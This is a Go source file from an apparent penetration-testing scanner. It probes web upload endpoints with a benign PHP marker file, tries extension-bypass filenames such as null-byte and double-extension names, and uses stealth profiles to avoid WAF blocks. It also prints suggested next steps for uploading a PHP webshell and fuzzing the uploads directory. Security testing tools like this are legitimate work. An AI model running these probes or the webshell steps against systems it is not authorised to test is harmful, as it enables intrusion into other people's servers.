package probes

import (
	"fmt"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"

	"github.com/user/vantage/core"
)

// UploadProbe detects unrestricted file upload surfaces.
// It uses curl multipart POST with a benign PHP polyglot probe file.
// Confirmation: server returns a URL where the file is accessible AND
// the extension is not stripped (.php, .phtml, .phar, .shtml).
type UploadProbe struct{}

func (p *UploadProbe) Name() string { return "upload_surface" }

// uploadFilenames are probed in order — first confirmed extension wins.
var uploadFilenames = []string{
	"vantage_probe.php",
	"vantage_probe.php5",
	"vantage_probe.phtml",
	"vantage_probe.phar",
	"vantage_probe.shtml",
	"vantage_probe.jpg.php",
	"vantage_probe.php%00.jpg",
}

// uploadContent is a benign PHP probe — outputs a distinctive marker if executed.
// It is safe: no system calls, no file writes, no network.
const uploadContent = "<?php echo 'VANTAGE_PROBE_OK'; /* benign marker */ ?>"

func (p *UploadProbe) Run(sess *core.Session, h core.Hypothesis, ex *ProbeExecutor) (Result, error) {
	res := Result{ProbeType: p.Name(), Target: h.Endpoint}

	// Create temp file for upload.
	tmpDir, err := os.MkdirTemp("", "vantage-upload-*")
	if err != nil {
		return res, fmt.Errorf("mktemp: %w", err)
	}
	defer os.RemoveAll(tmpDir)

	if _, lookErr := exec.LookPath("curl"); lookErr != nil {
		return res, fmt.Errorf("curl not found")
	}

	sp := sess.ActiveStealthProfile

	for _, fname := range uploadFilenames {
		probePath := filepath.Join(tmpDir, fname)
		if writeErr := os.WriteFile(probePath, []byte(uploadContent), 0o644); writeErr != nil {
			continue
		}

		// Build curl multipart upload command.
		args := []string{"-sL", "--max-time", "20", "-w", "\n---VANTAGE_STATUS:%{http_code}"}
		if sp != nil {
			pa, fu := sp.CurlArgs(h.Endpoint)
			args = append(args, pa...)
			args = append(args, "-F", fmt.Sprintf("file=@%s", probePath))
			args = append(args, fu)
			sp.Sleep()
		} else {
			args = append(args, "-A", "Mozilla/5.0 (compatible; VANTAGE/0.8)")
			args = append(args, "-F", fmt.Sprintf("file=@%s", probePath))
			args = append(args, h.Endpoint)
		}

		out, _ := exec.Command("curl", args...).CombinedOutput()
		raw := string(out)
		body, statusCode := splitSentinel(raw)

		if statusCode == 403 || statusCode == 429 {
			res.Anomaly = core.AnomalyWAFBlock
			continue
		}

		// Look for an upload success URL in the response.
		uploadedURL := extractUploadedURL(body, h.Endpoint)
		if uploadedURL == "" {
			continue
		}

		// Probe whether the file is accessible and PHP was executed.
		checkBody, checkStatus, _ := ex.Fetch(uploadedURL)
		_ = checkStatus
		if strings.Contains(checkBody, "VANTAGE_PROBE_OK") {
			res.Confirmed = true
			res.Anomaly = core.AnomalyExpected
			res.Evidence = fmt.Sprintf("uploaded %s — executed at %s", fname, uploadedURL)
			res.RawOutput = truncate(checkBody, 300)
			return res, nil
		}
		// File accessible but not executed — still a finding (webshell storage).
		if checkStatus == 200 && uploadedURL != "" {
			res.Confirmed = true
			res.Anomaly = core.AnomalyExpected
			res.Evidence = fmt.Sprintf("uploaded %s accessible at %s (extension not stripped)", fname, uploadedURL)
			return res, nil
		}
	}

	if res.Anomaly == "" {
		res.Anomaly = AnomalyNeutral
	}
	return res, nil
}

// extractUploadedURL looks for a URL in the response body that contains the
// uploaded filename (crude heuristic for common upload success responses).
func extractUploadedURL(body, base string) string {
	baseHost := ""
	if u, err := url.Parse(base); err == nil {
		baseHost = u.Scheme + "://" + u.Host
	}
	for _, token := range strings.Fields(body) {
		// strip surrounding JSON quotes, HTML attributes
		token = strings.Trim(token, `"',><`)
		if strings.HasPrefix(token, "http") {
			for _, fname := range uploadFilenames {
				if strings.Contains(token, fname) || strings.Contains(token, "vantage_probe") {
					return token
				}
			}
		}
		if strings.HasPrefix(token, "/") && baseHost != "" {
			for _, fname := range uploadFilenames {
				if strings.Contains(token, fname) || strings.Contains(token, "vantage_probe") {
					return baseHost + token
				}
			}
		}
	}
	return ""
}

func splitSentinel(raw string) (body string, statusCode int) {
	const sentinel = "\n---VANTAGE_STATUS:"
	if idx := strings.LastIndex(raw, sentinel); idx >= 0 {
		statusStr := strings.TrimSpace(raw[idx+len(sentinel):])
		fmt.Sscanf(statusStr, "%d", &statusCode)
		body = raw[:idx]
	} else {
		body = raw
	}
	return
}

func nextStepsUpload(endpoint string) []string {
	return []string{
		fmt.Sprintf("# Upload a PHP webshell: curl -F 'file=@shell.php' '%s'", endpoint),
		fmt.Sprintf("# Try double extension bypass: shell.php%s", ".jpg"),
		fmt.Sprintf("# Check uploads directory: ffuf -u '%s/uploads/FUZZ.php' -w wordlist.txt", endpoint),
	}
}
